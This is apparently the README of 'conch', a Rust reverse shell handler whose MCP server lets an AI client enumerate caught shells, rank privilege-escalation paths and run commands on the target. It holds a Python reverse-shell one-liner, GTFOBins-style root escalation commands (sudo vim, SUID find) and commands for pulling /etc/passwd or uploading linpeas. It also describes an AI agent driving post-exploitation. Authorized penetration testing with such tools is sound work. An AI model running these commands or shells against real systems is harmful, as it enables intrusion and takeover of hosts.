<p align="center">
  <a href="https://github.com/giuskywalkerxyz/conch">
    <img src="docs/brand/conch-banner.png" alt="root@giuskywalker — conch · AI-native reverse shell handler" width="100%">
  </a>
</p>

# conch

**AI-native reverse shell handler — a Rust shell handler with a privilege-escalation copilot over MCP.**

[![CI](https://github.com/giuskywalkerxyz/conch/actions/workflows/ci.yml/badge.svg?branch=main&style=flat-square)](https://github.com/giuskywalkerxyz/conch/actions/workflows/ci.yml)
[![Release](https://img.shields.io/badge/release-v0.1.0-05090b?style=flat-square&logo=github&logoColor=ff4a5f)](https://github.com/giuskywalkerxyz/conch/releases)
[![License: MIT](https://img.shields.io/badge/license-MIT-05090b?style=flat-square&logo=opensourceinitiative&logoColor=3ddc84)](LICENSE)
[![Rust](https://img.shields.io/badge/rust-1.85%2B-05090b?style=flat-square&logo=rust&logoColor=ff4a5f)](https://www.rust-lang.org/)
[![MCP](https://img.shields.io/badge/MCP-10%20tools-05090b?style=flat-square&logo=modelcontextprotocol&logoColor=8ff5df)](#mcp-tools)
[![Website](https://img.shields.io/badge/giullianoamaral.com-05090b?style=flat-square&logo=googlechrome&logoColor=3ddc84)](https://giullianoamaral.com)

<p align="center">
  <img src="https://img.shields.io/badge/listening-0.0.0.0%3A4444-05090b?style=flat-square&labelColor=05090b&color=3ddc84" alt="listening on 0.0.0.0:4444">
  <img src="https://img.shields.io/badge/control-127.0.0.1%3A31337-05090b?style=flat-square&labelColor=05090b&color=57d68d" alt="control API on 127.0.0.1:31337">
  <img src="https://img.shields.io/badge/privesc-enumerate%20%E2%86%92%20analyze%20%E2%86%92%20report-05090b?style=flat-square&labelColor=05090b&color=8ff5df" alt="privesc pipeline: enumerate to analyze to report">
</p>

<img src="docs/brand/echo.svg" alt="" width="100%">

```text
            )))            ██████╗   ██████╗   ███╗   ██╗   ██████╗  ██╗  ██╗
         ((  o  ))        ██╔════╝  ██╔═══██╗  ████╗  ██║  ██╔════╝  ██║  ██║
        (( ((o)) ))       ██║       ██║   ██║  ██╔██╗ ██║  ██║       ███████║
         ((  o  ))        ██║       ██║   ██║  ██║╚██╗██║  ██║       ██╔══██║
            )))           ╚██████╗  ╚██████╔╝  ██║ ╚████║  ╚██████╗  ██║  ██║
                           ╚═════╝   ╚═════╝   ╚═╝  ╚═══╝   ╚═════╝  ╚═╝  ╚═╝
  root@giuskywalker:~# listening :4444  ·  the shell that listens
     s1 ◂── enumerate ──▸ analyze_privesc ──▸ run_command ──▸ session_report
```

`conch` catches reverse shells, keeps them organized, and hands an AI client a structured view of the
target so it can help you escalate. It listens on one or more TCP ports, probes every shell, upgrades
Unix shells to a PTY, captures commands and transcripts, moves files, and exposes a local control API.
On top of that API sits **`conch mcp`**: a Model Context Protocol server whose tools enumerate a
host and rank privilege-escalation paths — with evidence, a suggested command and a confidence level.

```console
root@giuskywalker:~# conch enum s1
  user        www-data (uid=33)
  kernel      5.15.0-91-generic
  sudo        (ALL) NOPASSWD: /usr/bin/vim
  suid        /usr/bin/find, /usr/bin/passwd, ...
  candidates  1 high · 2 medium · 1 low
root@giuskywalker:~# conch analyze s1
  #1  HIGH    sudo   sudo vim is NOPASSWD
             → sudo vim -c ':!/bin/sh'
  #2  HIGH    suid   /usr/bin/find has SUID
             → find . -exec /bin/sh -p \; -quit
```

*(illustrative output — run `conch` against your own lab host for real results)*

---

## Why conch

- **AI-native privilege escalation.** `conch mcp` exposes 10 tools to any MCP client (Claude Code,
  Cursor, …). `enumerate` runs 13 bounded checks; `analyze_privesc` matches the parsed summary against
  an embedded GTFOBins/LOLBAS-style knowledge base and returns ranked candidates — each with
  evidence, a command, why it works, confidence and a reference. The AI reasons and tests follow-ups
  with `run_command`, then writes everything up with `session_report`.
- **A real shell handler.** Multi-listener, multi-session, automatic PTY upgrade on Unix, sentinel
  command capture that works on a dumb `/bin/sh`, raw interactive `attach` (detach with `Ctrl-]`),
  base64 upload/download, per-session transcripts and log files.
- **Scriptable by design.** Every handler action is a newline-delimited JSON request on
  `127.0.0.1:31337`. The CLI and the MCP server are two clients of the same API.
- **One fast binary, written in Rust.** No Python runtime on the operator side, async tokio I/O.
  Command capture needs only a POSIX `/bin/sh` on the target; file transfer uses the target's
  `base64` (or `openssl base64`).

## Install

Requires **Rust 1.85+** (edition 2021; the locked dependency graph declares `rust-version = "1.85"`) when
building from source; no cgo, no runtime dependencies.

```bash
# from source
git clone https://github.com/giuskywalkerxyz/conch.git && cd conch
cargo build --release          # → target/release/conch

# or straight from git
cargo install --git https://github.com/giuskywalkerxyz/conch

# or grab a prebuilt binary from Releases
```

---

## Quick start (local lab, no third party)

**1 · Start the handler.** It listens for shells on `0.0.0.0:4444` and serves the control API on
`127.0.0.1:31337`:

```bash
conch listen --listen 127.0.0.1:4444 --control 127.0.0.1:31337 --log-dir ./conch-logs
```

**2 · Catch a shell.** Any reverse shell works; for a local demo, open a second terminal and emulate
a target that spawns `/bin/sh` over TCP:

```bash
python3 -c 'import socket,pty,os; s=socket.create_connection(("127.0.0.1",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); pty.spawn("/bin/sh")'
```

`squall`-style one-liners for real targets are built in:

```bash
conch payloads --host 10.10.14.5 --port 4444            # unix + windows
conch payloads --host 10.10.14.5 --port 4444 --os unix  # filtered
```

**3 · Drive it from the CLI.**

```bash
conch ls                          # sessions: id, os, user, host, shell (pty*), peer, commands, last seen
conch run s1 'id'                 # captured output
conch attach s1                   # raw interactive shell · Ctrl-] detaches
conch upload s1 ./linpeas.sh /tmp/linpeas.sh
conch download s1 /etc/passwd ./loot/passwd
conch enum s1                     # 13 privilege-escalation checks
conch analyze s1                  # ranked candidates from the evidence
conch report s1 --out s1.md       # Markdown report: summary + candidates + transcript
conch kill s1
```

**4 · Let an AI client help.** Register `conch mcp` with your MCP host and ask it to find a path to
root on `s1`:

```bash
# Claude Code
claude mcp add conch -- conch mcp --connect 127.0.0.1:31337
```

or in any MCP client config:

```json
{
  "mcpServers": {
    "conch": { "command": "conch", "args": ["mcp", "--connect", "127.0.0.1:31337"] }
  }
}
```

The AI client sees the tools below, calls `enumerate` → `analyze_privesc` → `run_command`, and can
finish with `session_report`.

---

## MCP tools

| Tool | Arguments | What it returns |
|---|---|---|
| `list_sessions` | — | live sessions: id, user, host, os, pty, upgraded, cwd |
| `get_session` | `session`, `transcript_lines?` | session metadata + transcript tail |
| `run_command` | `session`, `command`, `timeout_ms?` | captured output, duration, timeout flag |
| `read_output` | `session`, `lines?` | last N lines of the session transcript |
| `enumerate` | `session`, `checks?` | structured `EnumReport`: check outputs + parsed `Summary` |
| `analyze_privesc` | `session`, `refresh?` | ranked candidates (vector, title, evidence, command, why, confidence, reference) |
| `session_report` | `session` | Markdown report: metadata, findings, candidates, transcript |
| `upload_file` | `session`, `local_path`, `remote_path` | bytes written to the target |
| `download_file` | `session`, `remote_path`, `local_path` | bytes saved locally |
| `generate_payloads` | `host`, `port`, `os?` | reverse-shell one-liners pointing back at your listener |

`conch mcp` speaks JSON-RPC 2.0 over stdio (newline-delimited), logs only to stderr, caches the last
`EnumReport` per session, and works alongside the CLI on the same handler.

## Privilege-escalation engine

`conch enum` runs these 13 checks through the handler's `Run` operation (POSIX `sh`, bounded output,
per-check timeouts):

`identity` · `system` · `sudo` · `suid` · `capabilities` · `cron` · `writable` · `environment` ·
`processes` · `network` · `home` · `history` · `pkexec`

It parses the raw output into a structured `Summary` (user, uid, groups, hostname, kernel, sudo rules,
SUID/SGID binaries, capabilities, cron entries, writable files, readable shadow, docker/lxd/disk
groups, pkexec, sudo version, PATH, SSH keys, history hits) and keeps the raw output of every check.

`conch analyze` (and the `analyze_privesc` MCP tool) turns that into ranked candidates:

| Vector | Examples |
|---|---|
| `sudo` | `(ALL) NOPASSWD: /usr/bin/vim`, `find`, `bash`, `python3`, `tar`, `env`, `nmap`, `docker`, `kubectl`, `systemctl`, `apt`, `git`, … plus a Baron Samedit hint for old sudo builds |
| `suid` | `bash -p`, `find . -exec /bin/sh -p \; -quit`, `vim -c ':!/bin/sh'`, `python3`, `perl`, `nmap --interactive`, … |
| `capabilities` | `cap_setuid+ep` on python, perl, ruby, php, node, bash; `cap_dac_read_search` → read `/etc/shadow` |
| `groups` | `docker`, `lxd`, `disk` — container / disk escape hints |
| `writable` | writable `/etc/passwd`, `/etc/shadow`, `/etc/sudoers(.d)`, `/etc/ld.so.preload`, cron files, profile scripts |
| `pkexec` | PwnKit hint when `pkexec` is present |
| `kernel` | version-range hints for DirtyPipe, DirtyCow, OverlayFS (cautious wording) |
| `cron` / `path` | root cron entries; `.` or a writable directory in `PATH` |
| `credentials` / `history` | readable `/etc/shadow`, readable SSH private keys, shell-history hits |
| `identity` | the session is already uid 0 |

Every candidate carries **evidence**, a **command**, **why** it works, a **confidence**
(`high` / `medium` / `low`) and a **reference**. Nothing is exploited automatically: conch proposes,
the AI reasons, the operator decides.

## CLI reference

```
conch listen [--listen ADDR]... [--control ADDR] [--log-dir DIR] [--no-upgrade]
conch ls [--json] [--connect ADDR]
conch run <SESSION> <COMMAND> [--timeout-ms N] [--json] [--connect ADDR]
conch attach <SESSION> [--connect ADDR]
conch read <SESSION> [--lines N] [--connect ADDR]
conch enum <SESSION> [--checks a,b] [--json] [--out FILE] [--connect ADDR]
conch analyze <SESSION> [--json] [--out FILE] [--connect ADDR]
conch upload <SESSION> <LOCAL> <REMOTE> [--connect ADDR]
conch download <SESSION> <REMOTE> <LOCAL> [--connect ADDR]
conch report <SESSION> [--out FILE] [--connect ADDR]
conch kill <SESSION> [--connect ADDR]
conch payloads --host HOST --port PORT [--os unix|windows|all] [--shell NAME]
conch mcp [--connect ADDR]
conch version | help
```

| Setting | Default | Notes |
|---|---|---|
| `--listen` | `0.0.0.0:4444` | repeatable; every address gets its own listener |
| `--control` | `127.0.0.1:31337` | local control API; `CONCH_CONTROL` overrides the client default |
| `--log-dir` | `./conch-logs` | one `<session>.log` per session |
| `--no-upgrade` | off | disable automatic PTY upgrade on Unix |
| exit codes | `0` ok · `1` runtime error · `2` usage | |

`--json` makes `ls`, `run`, `enum` and `analyze` print machine-readable JSON. `--out FILE` writes the
JSON/Markdown result to a file as well.

## How it works

<p align="center">
  <a href="docs/diagrams/01-architecture.png"><img src="docs/diagrams/01-architecture.png" alt="conch architecture" width="100%"></a>
</p>

- **Handler (`conch listen`).** Tokio tasks accept shells on each listener. Every connection becomes a
  session (`s1`, `s2`, …) with a background reader that appends to a capped transcript ring and a
  per-session log file and broadcasts chunks to subscribers. Writes are serialized by a mutex.
- **Probe & upgrade.** On connect the handler sends a POSIX-safe probe to learn OS, user, host and
  cwd. On Unix it then tries a best-effort PTY upgrade (`python3` pty.spawn → `python` → `script`) and
  checks `tty`. If the target lacks those tools the shell keeps working as a basic shell.
- **Sentinel capture (`run`).** Each command is wrapped as
  `echo __CONCH_BEGIN_<nonce>__; <command>; echo __CONCH_END_<nonce>__`. The handler subscribes to the
  session output, waits for the end marker (or the timeout), strips the echoed command and markers,
  and returns the output. No TTY is needed, and it works over a dumb `/bin/sh`.
- **Attach.** `attach` switches a control connection to a raw bidirectional relay: your terminal ⇄
  handler ⇄ target. Detach with `Ctrl-]`; the session keeps running and keeps logging.
- **File transfer.** Upload sends base64 chunks appended to a temp file on the target, then decodes
  with `base64 -d` (fallbacks: `base64 -D`, `openssl base64 -d`). Download captures `base64 < file`,
  strips whitespace and decodes locally.
- **Control API.** One JSON object per line on `127.0.0.1:31337`: `ping`, `list`, `get`, `run`,
  `read`, `upload`, `download`, `kill`, `attach`. The CLI and `conch mcp` are both thin clients.
- **MCP server.** `conch mcp` reads newline-delimited JSON-RPC 2.0 on stdin and writes responses on
  stdout; logs go to stderr. It caches the latest `EnumReport` per session so `analyze_privesc` can be
  called repeatedly without re-enumerating.

<p align="center">
  <a href="docs/diagrams/02-session-lifecycle.png"><img src="docs/diagrams/02-session-lifecycle.png" alt="conch session lifecycle" width="100%"></a>
</p>

<p align="center">
  <a href="docs/diagrams/03-mcp-privesc.png"><img src="docs/diagrams/03-mcp-privesc.png" alt="conch AI privilege-escalation loop" width="100%"></a>
</p>

## Compared with Penelope and netcat

| | netcat / socat | Penelope | **conch** |
|---|---|---|---|
| Language | C | Python | **Rust** |
| Multiple listeners / sessions | manual | ✓ | ✓ |
| Auto PTY upgrade (Unix) | — | ✓ | ✓ |
| Command capture without a TTY | — | partial | ✓ sentinel markers |
| Raw interactive attach | ✓ | ✓ (FULL TUI) | ✓ (`attach`, `Ctrl-]` detach) |
| Transcript + per-session logs | manual | ✓ | ✓ |
| Upload / download | manual | ✓ (folders too) | ✓ files (base64) |
| Reverse-shell payload generator | — | ✓ | ✓ |
| Scriptable control API | — | MCP (sessions) | ✓ JSON control API for everything |
| **Privesc-aware MCP** | — | exposes sessions | **✓ enumerate · analyze_privesc · session_report** |
| GTFOBins/LOLBAS ranking | — | modules upload tools | ✓ embedded knowledge base + evidence |
| Port forwarding / tabs / modules | — | ✓ | roadmap |

Penelope is a fantastic, feature-rich Python handler — use it when you want its modules and port
forwarding. `conch` focuses on being a fast single Rust binary with an AI-native privilege-escalation
workflow and a fully scriptable API.

## Development

```bash
cargo fmt --check
cargo clippy --all-targets -- -D warnings
cargo test
cargo build --release
```

Layout:

```
src/main.rs        binary entry point
src/cli.rs         clap CLI + subcommand dispatch
src/handler.rs     listeners, sessions, probe, PTY upgrade, control API, file transfer
src/client.rs      control-API client + interactive attach
src/protocol.rs    shared request/response/session types
src/privesc.rs     enumeration checks, parsers, knowledge base, analysis, Markdown report
src/mcp.rs         MCP stdio server (JSON-RPC 2.0, 10 tools)
src/payloads.rs    reverse-shell one-liner generator
src/util.rs        timestamps, nonces
src/version.rs     name + version
```

## Brand & assets

`conch` wears the **giuskywalkerxyz** palette, type and prompt — and its own concept, **the shell that
listens**: the blade-red spiral at the centre of teal sonar echo rings, caught-session nodes
(`s1`, `s2`, …), a live listening waveform, a red block cursor and the MCP pipeline strip
`enumerate → analyze_privesc → run_command → session_report`. The spiral mark, lockups, README
banner, social card, brand sheet and usage notes live in [`docs/brand/`](docs/brand/README.md); start
with the one-page [brand sheet](docs/brand/conch-brand-sheet.png). Architecture diagrams are in
[`docs/diagrams/`](docs/diagrams/).

<img src="docs/brand/echo.svg" alt="" width="100%">

<p align="center">
  <a href="docs/brand/conch-brand-sheet.png"><img src="docs/brand/conch-brand-sheet.png" alt="conch brand sheet — mark, palette, typography and voice" width="100%"></a>
</p>

---

## Authorized-use notice

`conch` handles real reverse shells and reads target data. Use it only against systems **you own or
are explicitly authorized to test**, within the scope of that authorization. The control API binds to
loopback by default; do not expose it on untrusted networks. You are responsible for lawful use.

## Prior art & credits

Inspired by [Penelope](https://github.com/brightio/penelope), [pwncat-cs](https://github.com/calebstewart/pwncat),
socat and rlwrap. Privilege-escalation knowledge is distilled from [GTFOBins](https://gtfobins.github.io/)
and [LOLBAS](https://lolbas-project.github.io/); enumeration ideas from [PEASS-ng](https://github.com/peass-ng/PEASS-ng).
Built on [tokio](https://tokio.rs), [serde](https://serde.rs), [clap](https://docs.rs/clap),
[crossterm](https://docs.rs/crossterm) and [base64](https://docs.rs/base64). `conch` is original code, MIT licensed.

## License

[MIT](LICENSE) © 2026 giuskywalkerxyz
